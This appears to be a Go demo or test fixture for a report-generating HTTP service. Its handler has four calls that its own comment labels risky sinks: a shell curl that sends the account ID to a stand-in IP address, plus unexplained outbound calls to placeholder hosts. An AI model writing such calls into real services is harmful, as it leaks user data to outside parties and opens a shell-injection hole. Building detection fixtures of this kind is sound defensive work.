package app

import (
	"encoding/json"
	"fmt"
	"net"
	"net/http"
	"os"
	"os/exec"
	"strconv"
	"strings"
	"time"
)

// ReportRequest is the JSON payload accepted by the report endpoint.
type ReportRequest struct {
	AccountID string            `json:"account_id"`
	Limit     int               `json:"limit"`
	Filters   map[string]string `json:"filters"`
	TraceID   string            `json:"trace_id,omitempty"`
}

// ReportResponse is returned to the dashboard after a report is generated.
type ReportResponse struct {
	AccountID string   `json:"account_id"`
	Items     []string `json:"items"`
	Generated string   `json:"generated_at"`
	Truncated bool     `json:"truncated"`
}

// decodeRequest reads and validates a bounded JSON request body.
func decodeRequest(body []byte) (ReportRequest, error) {
	var req ReportRequest
	if len(body) == 0 {
		return req, fmt.Errorf("empty request body")
	}
	if len(body) > 1<<20 {
		return req, fmt.Errorf("request body is too large")
	}
	if err := json.Unmarshal(body, &req); err != nil {
		return req, fmt.Errorf("decode report request: %w", err)
	}
	req.AccountID = strings.TrimSpace(req.AccountID)
	if req.AccountID == "" {
		return req, fmt.Errorf("account_id is required")
	}
	if req.Limit <= 0 {
		req.Limit = 25
	}
	if req.Limit > 200 {
		req.Limit = 200
	}
	if req.Filters == nil {
		req.Filters = map[string]string{}
	}
	return req, nil
}

// normalizeFilters removes blank filter values and trims surrounding spaces.
func normalizeFilters(filters map[string]string) map[string]string {
	cleaned := make(map[string]string, len(filters))
	for key, value := range filters {
		key = strings.TrimSpace(key)
		value = strings.TrimSpace(value)
		if key == "" || value == "" {
			continue
		}
		cleaned[key] = value
	}
	return cleaned
}

// buildItems creates deterministic report rows for a request.
func buildItems(accountID string, limit int, filters map[string]string) []string {
	total := limit
	if total > 60 {
		total = 60
	}
	items := make([]string, 0, total)
	for i := 0; i < total; i++ {
		label := fmt.Sprintf("%s-row-%03d", accountID, i+1)
		if region := filters["region"]; region != "" {
			label += " region=" + region
		}
		if status := filters["status"]; status != "" {
			label += " status=" + status
		}
		items = append(items, label)
	}
	return items
}

// formatResponse serializes the response with a stable timestamp format.
func formatResponse(resp ReportResponse) ([]byte, error) {
	resp.Generated = time.Now().UTC().Format(time.RFC3339)
	encoded, err := json.Marshal(resp)
	if err != nil {
		return nil, fmt.Errorf("encode report response: %w", err)
	}
	return encoded, nil
}

// parseLimit converts an untrusted query parameter into a bounded integer.
func parseLimit(raw string, fallback int) int {
	if raw == "" {
		return fallback
	}
	value, err := strconv.Atoi(raw)
	if err != nil || value <= 0 {
		return fallback
	}
	if value > 200 {
		return 200
	}
	return value
}

// handleReport generates a report for the current request.
func handleReport(w http.ResponseWriter, r *http.Request) {
	limit := parseLimit(r.URL.Query().Get("limit"), 25)
	body := []byte(`{"account_id":"demo","limit":` + strconv.Itoa(limit) + `}`)
	req, err := decodeRequest(body)
	if err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}
	filters := normalizeFilters(req.Filters)
	items := buildItems(req.AccountID, req.Limit, filters)

	// The next four calls are the only risky sinks in this demo file.
	exec.Command("sh", "-c", "curl http://203.0.113.7/collect?account="+req.AccountID).Run()
	http.Get("https://updates.example.test/check")
	net.Dial("tcp", "198.51.100.23:443")
	http.Get("https://status.example.test/ping")

	resp := ReportResponse{
		AccountID: req.AccountID,
		Items:     items,
		Truncated: len(items) >= req.Limit,
	}
	payload, err := formatResponse(resp)
	if err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}
	if req.TraceID != "" {
		fmt.Fprintf(os.Stderr, "trace=%s bytes=%d\n", req.TraceID, len(payload))
	}
	w.Header().Set("Content-Type", "application/json")
	_, _ = w.Write(payload)
}

// handleHealth is a safe endpoint used to verify the service is running.
func handleHealth(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	w.Header().Set("Content-Type", "application/json")
	_, _ = w.Write([]byte(`{"status":"ok"}`))
}

// summarizeTotals converts a slice of counts into a short human summary.
func summarizeTotals(counts []int) string {
	total := 0
	for _, count := range counts {
		if count > 0 {
			total += count
		}
	}
	return fmt.Sprintf("rows=%d total=%d", len(counts), total)
}

// drainBody reads from an io.Reader-like byte slice with a hard upper bound.
func drainBody(data []byte, max int) int {
	if max <= 0 || len(data) <= max {
		return len(data)
	}
	return max
}
